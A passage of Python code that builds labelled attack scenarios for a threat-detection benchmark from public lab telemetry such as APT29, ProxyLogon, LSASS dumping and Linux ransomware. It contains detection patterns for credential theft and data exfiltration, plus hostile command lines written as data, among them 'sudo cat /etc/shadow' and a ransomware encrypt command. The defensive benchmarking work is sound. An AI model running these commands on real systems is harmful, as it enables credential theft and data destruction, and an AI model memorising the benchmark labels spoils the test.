                "pid": int(ev.pid) if ev.pid.isdigit() else 2000,
                "ppid": int(ev.ppid) if ev.ppid.isdigit() else 1,
                "image": ev.image_path or "/bin/sh",
                "cmd": ev.command_line,
            }
        )
    return out


def _add_linux_proc_pair(
    writer: ScenarioWriter,
    rel_fp: str,
    *,
    ts: float,
    host: str,
    user: str,
    pid: int,
    ppid: int,
    image: str,
    cmd: str,
    parent_image: str = "/bin/bash",
    step: str | None = None,
    tactics: list[str] | None = None,
    duration: float = 1.2,
    flow_dst: tuple[str, int] | None = None,
) -> None:
    oid = det_uuid(f"ecar-pair:{host}:{pid}:{ts:.3f}:{cmd}")
    aid = det_uuid(f"ecar-actor:{host}:{ppid}:{parent_image}")
    writer.add(
        rel_fp,
        make_linux_ecar(
            ts=ts,
            host=host,
            user=user,
            pid=pid,
            ppid=ppid,
            image=image,
            cmd=cmd,
            parent_image=parent_image,
            action="CREATE",
            object_id=oid,
            actor_id=aid,
        ),
        step=step,
        tactics=tactics,
    )
    if flow_dst is not None:
        dst_ip, dst_port = flow_dst
        writer.add(
            rel_fp,
            make_linux_ecar(
                ts=ts + 0.3,
                host=host,
                user=user,
                pid=pid,
                ppid=ppid,
                image=image,
                cmd=cmd,
                parent_image=parent_image,
                action="CONNECT",
                obj_type="FLOW",
                object_id=det_uuid(f"ecar-flow:{host}:{pid}:{dst_ip}:{dst_port}"),
                actor_id=oid,
                extra_props={
                    "src_ip": "10.42.20.4",
                    "src_port": 49152 + (pid % 10000),
                    "dst_ip": dst_ip,
                    "dst_port": dst_port,
                    "l4protocol": "TCP",
                    "direction": "outbound",
                },
            ),
        )
    writer.add(
        rel_fp,
        make_linux_ecar(
            ts=ts + duration,
            host=host,
            user=user,
            pid=pid,
            ppid=ppid,
            image=image,
            cmd=cmd,
            parent_image=parent_image,
            action="TERMINATE",
            object_id=oid,
            actor_id=aid,
        ),
    )


def build_dev_01_apt29(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-01-apt29-eval-day1",
        "dev-01-apt29-eval-day1",
        "dev",
        "MITRE ATT&CK Evaluations Round 2 (APT29 Day 1) native multi-host Sysmon/Security + native Zeek",
    )
    def drop_fn(obj: dict[str, Any]) -> bool:
        ts_s = str(obj.get("TimeCreated") or obj.get("@timestamp") or "")
        if ts_s >= "2020-05-02T03:18:30":
            return True
        host = str(obj.get("Hostname") or "").upper()
        cmd = str(obj.get("CommandLine") or "").strip().lower()
        return host.startswith("NEWYORK") and cmd in ('"cmd"', "cmd")

    recs = thin_apt29_host_records(
        [obj for obj in pool.apt29_day1_records() if not drop_fn(obj)],
        sysmon3_head=1,
        sysmon3_mid=1,
        sysmon3_tail=1,
        burst_head=1,
        burst_tail=1,
    )

    def tag_fn(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        host = str(obj.get("Hostname") or "").lower()
        img = str(obj.get("Image") or obj.get("NewProcessName") or obj.get("SourceImage") or "").lower()
        pimg = str(obj.get("ParentImage") or obj.get("ParentProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        tgt = str(obj.get("TargetImage") or obj.get("ServiceFileName") or obj.get("RelativeTargetName") or "").lower()
        ga = str(obj.get("GrantedAccess") or "").lower()
        if eid in ("1", "4688") and "3aka3.scr" in (img + cmd) and "sdelete" not in img:
            return ("rtlo_exec", ["TA0002", "TA0005"])
        if eid in ("1", "4688") and "scranton" in host and (
            ("csc.exe" in img and "powershell.exe" in pimg) or ("cvtres.exe" in img and "csc.exe" in pimg)
        ):
            return ("csharp_compile", ["TA0002", "TA0005"])
        if eid in ("1", "4688") and "sdclt.exe" in img and "scranton" in host:
            return ("sdclt_uac", ["TA0004"])
        if eid in ("1", "4688") and "system.drawing.bitmap" in cmd:
            return ("stego_ps", ["TA0002", "TA0005"])
        if eid == "4697" and "javamtsup.exe" in tgt:
            return ("persist_svc", ["TA0003"])
        if eid == "8" and "powershell" in img and "lsass.exe" in tgt:
            return ("lsass_cred", ["TA0006", "TA0005"])
        if eid == "10" and "powershell" in img and "lsass.exe" in tgt and ga in (
            "0x1010",
            "0x1410",
            "0x143a",
            "0x1fffff",
            "0x1038",
            "0x1438",
            "0x1f3fff",
        ):
            return ("lsass_cred", ["TA0006"])
        if eid in ("1", "4688") and "davclnt.dll,davsetcookie" in cmd:
            return ("webdav_c2", ["TA0011"])
        if eid in ("1", "4688") and "nashua" in host and "wsmprovhost.exe" in img:
            return ("winrm_lateral", ["TA0008", "TA0002"])
        if eid in ("1", "4688") and "psexec64.exe" in img and "nashua" in cmd:
            return ("psexec_lateral", ["TA0008"])
        if eid == "5145" and "nashua" in host and ("temp\\python.exe" in tgt or "psexesvc" in tgt):
            return ("psexec_lateral", ["TA0008"])
        if eid == "4697" and "psexesvc.exe" in tgt and "nashua" in host:
            return ("psexec_lateral", ["TA0008", "TA0002"])
        if eid in ("1", "4688") and "nashua" in host and "c:\\windows\\temp\\python.exe" in img:
            return ("psexec_lateral", ["TA0002", "TA0008"])
        if eid in ("1", "4688") and "rar.exe" in img and "working.zip" in cmd:
            return ("rar_collect", ["TA0009"])
        if eid == "3":
            dst_ip = str(obj.get("DestinationIp") or "").strip()
            dst_port = str(obj.get("DestinationPort") or "").strip()
            if dst_ip == "192.168.0.4":
                if dst_port == "80":
                    return ("webdav_c2", ["TA0011"])
                return ("c2_beacon", ["TA0011"])
            if dst_ip == "192.168.0.5":
                return ("c2_beacon", ["TA0011"])
        if eid in ("1", "4688") and "sdelete64.exe" in img:
            return ("sdelete_evasion", ["TA0005"])
        return None

    emit_otrf_records(w, recs, tag_fn=tag_fn, max_bg_per_stream=10000)

    def zeek_apt29_day1_rule(zfile: str, raw: dict[str, Any]) -> tuple[str, list[str]] | None:
        if zfile not in ("conn.json", "http.json", "ssl.json"):
            return None
        oh = str(raw.get("id.orig_h") or "")
        rh = str(raw.get("id.resp_h") or "")
        rp = str(raw.get("id.resp_p") or "")
        peers = {oh, rh}
        if "192.168.0.4" in peers:
            if rp == "80" or zfile == "http.json":
                return ("webdav_c2", ["TA0011"])
            return ("c2_beacon", ["TA0011"])
        if "192.168.0.5" in peers:
            return ("c2_beacon", ["TA0011"])
        if oh == "10.0.1.4" and rh == "10.0.1.6" and rp == "5985":
            return ("winrm_lateral", ["TA0008"])
        return None

    w.add_zeek_rule(zeek_apt29_day1_rule)
    zeek_offset = 182160.0
    merged_zeek: dict[str, list[dict[str, Any]]] = defaultdict(list)
    for zname in ("SCRANTON-zeek_logs.zip", "NASHUA-zeek_logs.zip"):
        streams = load_otrf_zeek_zip(zname, ts_offset=zeek_offset)
        for fname, items in streams.items():
            merged_zeek[fname].extend(items)
    thinned_zeek = thin_zeek_c2_sessions(
        merged_zeek,
        target_ips={"192.168.0.4", "192.168.0.5"},
        target_ports={"5985"},
        head=1,
        mid=1,
        tail=1,
    )
    for fname, items in thinned_zeek.items():
        for it in items:
            w.add(
                f"data/SENSOR-DMEVALS/{fname}",
                json.dumps(it, ensure_ascii=False, separators=(",", ":")),
                zeek_raw=it,
            )
    return w.finalize()


def build_dev_02_oilrig(_pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-02-oilrig-ecar-exfil",
        "dev-02-oilrig-ecar-exfil",
        "dev",
        "Research APT OilRig authentic continuous native eCAR telemetry",
    )
    src = EXTERNAL_SCENARIOS / "research-apt-oilrig-first-200000" / "data" / "localhost" / "ecar.json"
    child_pids: set[int] = set()
    host = "FIN-WKS-07.oilrig.local"
    with src.open("r", encoding="utf-8") as f:
        for idx, raw in enumerate(f, 1):
            if idx > 82000:
                break
            obj = json.loads(raw)
            obj["hostname"] = host
            props = obj.get("properties") or {}
            if "command_line" in props and isinstance(props["command_line"], str):
                props["command_line"] = sanitize_text(props["command_line"])
            pid = obj.get("pid")
            ppid = obj.get("ppid")
            is_proc_create = obj.get("object") == "PROCESS" and obj.get("action") == "CREATE"
            step: str | None = None
            tactics: list[str] | None = None
            if is_proc_create and idx <= 42000 and (
                ppid == 36252 or pid == 36252 or (isinstance(ppid, int) and ppid in child_pids)
            ):
                if isinstance(pid, int):
                    child_pids.add(pid)
                cl = str(props.get("command_line") or "").lower()
                if "plink.exe" in cl and "invoke-webrequest" in cl:
                    step, tactics = "tool_transfer", ["TA0011", "TA0002"]
                elif "plink.exe" in cl and "-ssh" in cl:
                    step, tactics = "ssh_tunnel", ["TA0011"]
                elif "curl" in cl and "exfil.txt" in cl:
                    step, tactics = "web_exfil", ["TA0010"]
                elif "attrib" in cl and "+h" in cl:
                    step, tactics = "hide_artifact", ["TA0005"]
                elif "b.exe" in cl or "username.vbs" in cl:
                    step, tactics = "payload_exec", ["TA0002"]
                elif "net " in cl and ("domain" in cl or "administrators" in cl):
                    step, tactics = "domain_recon", ["TA0007"]
                else:
                    step, tactics = "host_collect", ["TA0007", "TA0009"]
            line = json.dumps(obj, ensure_ascii=False, separators=(",", ":"))
            w.add(f"data/{host}/ecar.json", line, step=step, tactics=tactics)
    return w.finalize()


def build_dev_03_msf_comsvcs(_pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-03-msf-comsvcs-lsass",
        "dev-03-msf-comsvcs-lsass",
        "dev",
        "OTRF LSASS Campaign 03 native Sysmon/Security + native Zeek (Metasploit + getsystem + svchost injection + comsvcs MiniDump)",
    )

    def drop_fn(obj: dict[str, Any]) -> bool:
        ts_s = str(obj.get("TimeCreated") or obj.get("@timestamp") or "")
        return ts_s >= "2023-08-18T09:02:50"

    def tag_fn(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or obj.get("SourceImage") or "").lower()
        pimg = str(obj.get("ParentImage") or obj.get("ParentProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        tgt = str(obj.get("TargetImage") or obj.get("ServiceFileName") or obj.get("ImageLoaded") or "").lower()
        ga = str(obj.get("GrantedAccess") or "").lower()
        if eid in ("1", "4688") and "winx64_payload.exe" in img:
            return ("payload_exec", ["TA0002"])
        if eid in ("1", "4688") and "winx64_payload.exe" in pimg and "cmd.exe" in img:
            return ("payload_exec", ["TA0002"])
        if eid in ("1", "4688") and (
            "systeminfo" in img or "whoami" in img or ("tasklist" in img and "nt authority\\system" in cmd)
        ):
            return ("host_recon", ["TA0007"])
        if eid == "4697" and "qfhaer.dll" in tgt:
            return ("getsystem_svc", ["TA0004", "TA0003"])
        if eid in ("1", "4688") and "qfhaer.dll" in cmd:
            return ("getsystem_svc", ["TA0004", "TA0002"])
        if eid == "7" and "qfhaer.dll" in tgt:
            return ("getsystem_svc", ["TA0004", "TA0005"])
        if eid == "8" and "winx64_payload.exe" in img and "svchost.exe" in tgt:
            return ("proc_inject", ["TA0005"])
        if eid in ("1", "4688") and "comsvcs.dll" in cmd and "minidump" in cmd:
            return ("comsvcs_lsass", ["TA0006"])
        if eid == "10" and "lsass.exe" in tgt and ("rundll32.exe" in img or "winx64_payload.exe" in img) and ga in (
            "0x1010",
            "0x1410",
            "0x143a",
            "0x1fffff",
        ):
            return ("comsvcs_lsass", ["TA0006"])
        return None

    emit_otrf_archive(
        w,
        "metasploit_comsvcs_lsass_memory_dump.zip",
        tag_fn=tag_fn,
        drop_fn=drop_fn,
        max_bg_per_stream=35000,
    )

    def zeek_dev03_rule(_zfile: str, raw: dict[str, Any]) -> tuple[str, list[str]] | None:
        oh = str(raw.get("id.orig_h") or "")
        rh = str(raw.get("id.resp_h") or "")
        tx = [str(x) for x in (raw.get("tx_hosts") or ())]
        rx = [str(x) for x in (raw.get("rx_hosts") or ())]
        if "10.0.5.13" in {oh, rh, *tx, *rx}:
            return ("payload_exec", ["TA0011"])
        return None

    w.add_zeek_rule(zeek_dev03_rule)
    zstreams = load_otrf_zeek_zip("metasploit_comsvcs_lsass_memory_dump_zeek_logs.zip", ts_offset=-25200.0)
    for fname, items in zstreams.items():
        for it in items:
            w.add(
                f"data/SENSOR-PANDALAB/{fname}",
                json.dumps(it, ensure_ascii=False, separators=(",", ":")),
                zeek_raw=it,
            )
    return w.finalize()


def build_dev_04_empire_dcsync_wmi(_pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-04-empire-dcsync-wmi",
        "dev-04-empire-dcsync-wmi",
        "dev",
        "OTRF Empire native multi-host Sysmon/Security (VBS launcher + Fodhelper UAC + WMI lateral + DCSync 4662 + Schtasks 4698)",
    )
    base_ts = 1715000000.0
    hmap = {
        "WORKSTATION5": "WORKSTATION5.theshire.local",
        "WORKSTATION6": "WORKSTATION6.theshire.local",
        "MORDORDC": "MORDORDC.theshire.local",
    }

    def tag_vbs(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        cmd = str(obj.get("CommandLine") or "").lower()
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        if eid in ("1", "4688") and ("launcher.vbs" in cmd or ("powershell" in img and "-enc" in cmd)):
            return ("vbs_exec", ["TA0002"])
        if eid in ("1", "4688") and "whoami.exe" in img:
            return ("init_recon", ["TA0007"])
        return None

    def tag_uac(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        cmd = str(obj.get("CommandLine") or "").lower()
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        pimg = str(obj.get("ParentImage") or obj.get("ParentProcessName") or "").lower()
        tgt = str(obj.get("TargetObject") or "").lower()
        if eid == "13" and "ms-settings\\shell\\open\\command" in tgt:
            return ("uac_fodhelper", ["TA0004"])
        if eid in ("1", "4688") and ("fodhelper.exe" in img or "fodhelper.exe" in pimg):
            return ("uac_fodhelper", ["TA0004"])
        if eid in ("1", "4688") and "powershell" in img and "-enc" in cmd:
            return ("uac_fodhelper", ["TA0002", "TA0004"])
        if eid in ("1", "4688") and "whoami.exe" in img:
            return ("init_recon", ["TA0007"])
        return None

    def tag_wmi(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        pimg = str(obj.get("ParentImage") or obj.get("ParentProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "wmiprvse.exe" in pimg and "powershell" in img and "-enc" in cmd:
            return ("wmi_lateral", ["TA0008", "TA0002"])
        if eid in ("1", "4688") and "powershell" in img and "-enc" in cmd:
            return ("wmi_lateral", ["TA0008", "TA0002"])
        if eid in ("1", "4688") and "whoami.exe" in img:
            return ("wmi_lateral", ["TA0007"])
        return None

    def tag_dcsync(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        props = str(obj.get("Properties") or "").lower()
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        if eid == "4662" and ("1131f6aa" in props or "1131f6ad" in props):
            return ("dcsync_dc", ["TA0006"])
        if eid in ("1", "4688") and "whoami.exe" in img:
            return ("init_recon", ["TA0007"])
        return None

    def tag_schtask(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        cmd = str(obj.get("CommandLine") or "").lower()
        tn = str(obj.get("TaskName") or "").lower()
        if eid in ("1", "4688") and "schtasks" in cmd and "/create" in cmd:
            return ("schtask_persist", ["TA0003"])
        if eid == "4698" and ("mordorschtask" in tn or "wintelemetrysync" in tn):
            return ("schtask_persist", ["TA0003"])
        return None

    emit_otrf_archive(w, "empire_launcher_vbs.zip", tag_fn=tag_vbs, host_map=hmap, target_base_ts=base_ts, max_bg_per_stream=2000)
    emit_otrf_archive(w, "empire_uac_shellapi_fodhelper.zip", tag_fn=tag_uac, host_map=hmap, target_base_ts=base_ts + 420, max_bg_per_stream=3000)
    emit_otrf_archive(w, "empire_wmi_dcerpc_wmi_IWbemServices_ExecMethod.zip", tag_fn=tag_wmi, host_map=hmap, target_base_ts=base_ts + 960, max_bg_per_stream=3500)
    emit_otrf_archive(w, "empire_dcsync_dcerpc_drsuapi_DsGetNCChanges.zip", tag_fn=tag_dcsync, host_map=hmap, target_base_ts=base_ts + 1500, max_bg_per_stream=2000)
    emit_otrf_archive(w, "empire_schtasks_creation_standard_user.zip", tag_fn=tag_schtask, host_map=hmap, target_base_ts=base_ts + 2100, max_bg_per_stream=1500)
    return w.finalize()


def build_dev_05_impair_vs_stealth(_pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-05-impair-vs-stealth",
        "dev-05-impair-vs-stealth",
        "dev",
        "OTRF native Sysmon/Security (auditpol+4719 + wevtutil set-log TA0112 vs CreateRemoteThread DLL injection + InstallUtil TA0005)",
    )
    base_ts = 1716000000.0
    hmap = {
        "pedro-computer": "SEC-WKS-01.corp.local",
        "DESKTOP-CQF82L6": "SEC-WKS-01.corp.local",
        "WORKSTATION5": "SEC-WKS-02.corp.local",
        "WORKSTATION5.mordor.local": "SEC-WKS-02.corp.local",
        "WORKSTATION5.theshire.local": "SEC-WKS-02.corp.local",
        "WORKSTATION6.mordor.local": "SEC-WKS-03.corp.local",
        "WORKSTATION6.theshire.local": "SEC-WKS-03.corp.local",
        "MORDORDC.mordor.local": "DC-CORP-01.corp.local",
        "MORDORDC.theshire.local": "DC-CORP-01.corp.local",
    }

    def tag_auditpol(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "payload.exe" in img:
            return ("loader_exec", ["TA0002"])
        if eid in ("1", "4688") and "auditpol.exe" in img and ("disable" in cmd or "/clear" in cmd or "/remove" in cmd):
            return ("auditpol_impair", ["TA0112"])
        if eid == "4719":
            return ("auditpol_impair", ["TA0112"])
        return None

    def tag_wevtutil(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "payload.exe" in img:
            return ("loader_exec", ["TA0002"])
        if eid in ("1", "4688") and "wevtutil.exe" in img and ("set-log" in cmd or "get-log" in cmd):
            return ("wevtutil_impair", ["TA0112"])
        return None

    def tag_dllinj(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("SourceImage") or "").lower()
        tgt = str(obj.get("TargetImage") or "").lower()
        if eid == "8" and "powershell" in img and "notepad.exe" in tgt:
            return ("dll_inject_stealth", ["TA0005"])
        return None

    def tag_installutil(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "installutil.exe" in cmd and "grunthttp.dll" in cmd:
            return ("installutil_stealth", ["TA0005", "TA0002"])
        return None

    emit_otrf_archive(w, "auditpol_system_user_auditpolicy_modification.zip", tag_fn=tag_auditpol, host_map=hmap, target_base_ts=base_ts, max_bg_per_stream=10000)
    emit_otrf_archive(w, "cmd_wevtutil_modify_security_eventlog_path.zip", tag_fn=tag_wevtutil, host_map=hmap, target_base_ts=base_ts + 400, max_bg_per_stream=12000)
    emit_otrf_archive(w, "empire_dllinjection_LoadLibrary_CreateRemoteThread.zip", tag_fn=tag_dllinj, host_map=hmap, target_base_ts=base_ts + 900, max_bg_per_stream=6000)
    emit_otrf_archive(w, "covenant_installutil.zip", tag_fn=tag_installutil, host_map=hmap, target_base_ts=base_ts + 1300, max_bg_per_stream=2000)
    return w.finalize()


def build_dev_06_proxylogon(_pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-06-proxylogon-webshell",
        "dev-06-proxylogon-webshell",
        "dev",
        "OTRF Exchange ProxyLogon native Sysmon/Security + IIS web_access.log + Empire Run-key persistence + Esentutl SAM dump",
    )
    base_ts = 1615685970.0
    hmap = {
        "MXS01.azsentinel.local": "MXS01.azsentinel.local",
        "WORKSTATION5": "MXS01.azsentinel.local",
        "WORKSTATION5.mordor.local": "MXS01.azsentinel.local",
        "MORDORDC.mordor.local": "DC01.azsentinel.local",
        "WORKSTATION6.mordor.local": "WKS02.azsentinel.local",
    }

    def tag_proxylogon(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "public-poc.py" in cmd:
            return ("proxylogon_exploit", ["TA0001", "TA0002"])
        if eid in ("1", "4688") and ("cmd /c whoami" in cmd or img.endswith("\\whoami.exe")):
            return ("webshell_recon", ["TA0002", "TA0007"])
        return None

    def tag_runkey(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        tgt = str(obj.get("TargetObject") or "").lower()
        if eid == "13" and "\\currentversion\\run\\updater" in tgt:
            return ("runkey_persist", ["TA0003"])
        return None

    def tag_sam(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "esentutl.exe" in img and "sam" in cmd:
            return ("sam_esentutl", ["TA0006"])
        return None

    emit_otrf_archive(w, "proxylogon_ssrf_rce_poc.zip", tag_fn=tag_proxylogon, host_map=hmap, max_bg_per_stream=10000)
    emit_otrf_archive(w, "empire_persistence_registry_modification_run_keys_elevated_user.zip", tag_fn=tag_runkey, host_map=hmap, target_base_ts=base_ts + 240, max_bg_per_stream=1000)
    emit_otrf_archive(w, "cmd_sam_copy_esentutl.zip", tag_fn=tag_sam, drop_fn=_is_lab_setup_1102, host_map=hmap, target_base_ts=base_ts + 420, max_bg_per_stream=1000)

    _, web_bg = load_cyberclear_linux_bg(base_ts - 600)
    w.add_bulk("data/MXS01.azsentinel.local/web_access.log", web_bg[:250])
    w.add(
        "data/MXS01.azsentinel.local/web_access.log",
        f'185.220.101.44 - - [{fmt_clf_ts(base_ts + 40)}] "POST /ecp/y.js HTTP/1.1" 200 1842 "-" "Mozilla/5.0 (compatible; ExchangeProbe/1.0)"',
        step="proxylogon_exploit",
        tactics=["TA0001"],
    )
    w.add(
        "data/MXS01.azsentinel.local/web_access.log",
        f'185.220.101.44 - - [{fmt_clf_ts(base_ts + 43)}] "POST /owa/auth/x.js HTTP/1.1" 200 412 "-" "Mozilla/5.0 (compatible; ExchangeProbe/1.0)"',
        step="proxylogon_exploit",
        tactics=["TA0001"],
    )
    w.add(
        "data/MXS01.azsentinel.local/web_access.log",
        f'185.220.101.44 - - [{fmt_clf_ts(base_ts + 45)}] "POST /aspnet_client/system_web/shell_diag.aspx HTTP/1.1" 200 94 "-" "Mozilla/5.0"',
        step="webshell_recon",
        tactics=["TA0003", "TA0002"],
    )
    w.add_bulk("data/MXS01.azsentinel.local/web_access.log", web_bg[250:])
    return w.finalize()


def build_dev_07_cyberclear_linux_web(_pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-07-cyberclear-linux-web-privesc",
        "dev-07-cyberclear-linux-web-privesc",
        "dev",
        "CyberClear native Linux (Nikto TA0043 + Python PTY + logrotten/linpeas + sudo /etc/shadow + rm PwnKit cleanup)",
    )
    base_ts = 1758116000.0
    host = "videoserver.lab.local"
    syslogs, web_bg = load_cyberclear_linux_bg(base_ts)
    w.add_bulk(f"data/{host}/syslog.log", syslogs)
    w.add_bulk(f"data/{host}/web_access.log", web_bg[:200])
    w.add_bulk(f"data/{host}/ecar.json", make_linux_bg_ecar(host, base_ts, count=180))

    nikto_p = EXTERNAL_SCENARIOS / "cyberclear-sample-006" / "data" / "videoserver" / "access.log.1.log"
    nikto_lines = nikto_p.read_text(encoding="utf-8", errors="replace").splitlines()[:12]
    for ln in nikto_lines:
        w.add(f"data/{host}/web_access.log", ln, step="nikto_recon", tactics=["TA0043"])
    w.add_bulk(f"data/{host}/web_access.log", web_bg[200:])

    for idx, ev in enumerate(extract_cyberclear_execves("cyberclear-sample-017")):
        ts = base_ts + 900 + idx * 12
        cl = ev["cmd"]
        low = cl.lower()
        if "pty.spawn" in low or low == "/bin/bash" or "stty rows" in low:
            step, tas = "pty_shell", ["TA0002"]
        elif "logrotten" in low or "linpeas" in low:
            step, tas = "privesc_prep", ["TA0004", "TA0007"]
        else:
            step, tas = None, None
        _add_linux_proc_pair(
            w,
            f"data/{host}/ecar.json",
            ts=ts,
            host=host,
            user=ev["user"],
            pid=ev["pid"],
            ppid=ev["ppid"],
            image=ev["image"],
            cmd=cl,
            step=step,
            tactics=tas,
        )

    w.add_bash_entry(
        f"data/{host}/bash_history/webadmin.bash_history",
        base_ts + 1150,
        "sudo cat /etc/shadow",
        step="shadow_cred",
        tactics=["TA0006", "TA0004"],
    )
    for idx, ev in enumerate(extract_cyberclear_execves("cyberclear-sample-003")):
        if "shadow" in ev["cmd"].lower():
            _add_linux_proc_pair(
                w,
                f"data/{host}/ecar.json",
                ts=base_ts + 1150 + idx * 2,
                host=host,
                user=ev["user"],
                pid=ev["pid"],
                ppid=ev["ppid"],
                image=ev["image"],
                cmd=ev["cmd"],
                step="shadow_cred",
                tactics=["TA0006", "TA0004"],
            )
    s3_auth = EXTERNAL_SCENARIOS / "cyberclear-sample-003" / "data" / "videoserver" / "auth.log"
    for line in s3_auth.read_text(encoding="utf-8", errors="replace").splitlines():
        if "shadow" in line.lower():
            w.add(f"data/{host}/syslog.log", line.strip(), step="shadow_cred", tactics=["TA0006", "TA0004"])

    for idx, ev in enumerate(extract_cyberclear_execves("cyberclear-sample-013")):
        low = ev["cmd"].lower()
        if "pwnkit" in low or "linpeas" in low or "readme.txt" in low:
            _add_linux_proc_pair(
                w,
                f"data/{host}/ecar.json",
                ts=base_ts + 1400 + idx * 10,
                host=host,
                user=ev["user"],
                pid=ev["pid"],
                ppid=ev["ppid"],
                image=ev["image"],
                cmd=ev["cmd"],
                step="cleanup_evasion",
                tactics=["TA0005"],
            )

    for i in range(60):
        w.add_bash_entry(
            f"data/{host}/bash_history/ops.bash_history",
            base_ts + i * 60,
            ["ls -la /var/www/html", "systemctl status apache2", "df -h", "uptime", "journalctl -n 20"][i % 5],
        )
    return w.finalize()


def build_dev_08_cyberclear_linux_ransom(_pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-08-cyberclear-linux-ssh-ransom",
        "dev-08-cyberclear-linux-ssh-ransom",
        "dev",
        "CyberClear native Linux multi-host (SSH brute-force->login + systemd auditf.service + promiscuous sniff + /opt/donotcry TA0040)",
    )
    base_ts = 1765535000.0
    host_repo = "reposerver.lab.local"
    host_fw = "inetfw.lab.local"
    host_share = "linuxshare.lab.local"

    syslogs, _ = load_cyberclear_linux_bg(base_ts)
    w.add_bulk(f"data/{host_repo}/syslog.log", syslogs[:300])

    s11_auth = EXTERNAL_SCENARIOS / "cyberclear-sample-011" / "data" / "reposerver" / "auth.log"
    failed_count = 0
    for line in s11_auth.read_text(encoding="utf-8", errors="replace").splitlines():
        line = line.strip()
        if "Failed password for john from 192.42.1.174" in line and failed_count < 8:
            w.add(f"data/{host_repo}/syslog.log", line, step="ssh_brute", tactics=["TA0006"])
            failed_count += 1
        elif "Accepted password for john from 192.42.1.174" in line:
            w.add(f"data/{host_repo}/syslog.log", line, step="ssh_login", tactics=["TA0001"])
    w.add_bulk(f"data/{host_repo}/syslog.log", syslogs[300:])

    w.add_bulk(f"data/{host_fw}/ecar.json", make_linux_bg_ecar(host_fw, base_ts, count=120))
    for idx, ev in enumerate(extract_cyberclear_execves("cyberclear-sample-015")):
        cl = ev["cmd"]
        low = cl.lower()
        if any(k in low for k in ("auditf.service", "/usr/bin/auditf", "systemctl daemon-reload")):
            _add_linux_proc_pair(
                w,
                f"data/{host_fw}/ecar.json",
                ts=base_ts + 1200 + idx * 5,
                host=host_fw,
                user=ev["user"],
                pid=ev["pid"],
                ppid=ev["ppid"],
                image=ev["image"],
                cmd=cl,
                step="systemd_persist",
                tactics=["TA0003"],
            )
    s15_kern = EXTERNAL_SCENARIOS / "cyberclear-sample-015" / "data" / "inetfw" / "kern.log"
    for line in s15_kern.read_text(encoding="utf-8", errors="replace").splitlines():
        if "promiscuous" in line.lower():
            w.add(f"data/{host_fw}/syslog.log", line.strip(), step="net_sniff", tactics=["TA0009"])

    w.add_bulk(f"data/{host_share}/ecar.json", make_linux_bg_ecar(host_share, base_ts, count=120))
    for idx, ev in enumerate(extract_cyberclear_execves("cyberclear-sample-007")):
        if "donotcry" in ev["cmd"].lower():
            _add_linux_proc_pair(
                w,
                f"data/{host_share}/ecar.json",
                ts=base_ts + 1800 + idx * 2,
                host=host_share,
                user=ev["user"],
                pid=ev["pid"],
                ppid=ev["ppid"],
                image=ev["image"],
                cmd=ev["cmd"],
                step="linux_ransom",
                tactics=["TA0040", "TA0005"],
            )
    w.add_bash_entry(
        f"data/{host_share}/bash_history/root.bash_history",
        base_ts + 1800,
        "/lib64/ld-linux-x86-64.so.2 /opt/donotcry encrypt /media/data/Images",
        step="linux_ransom",
        tactics=["TA0040"],
    )
    return w.finalize()


def build_dev_09_covenant_winrm_wmi(_pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
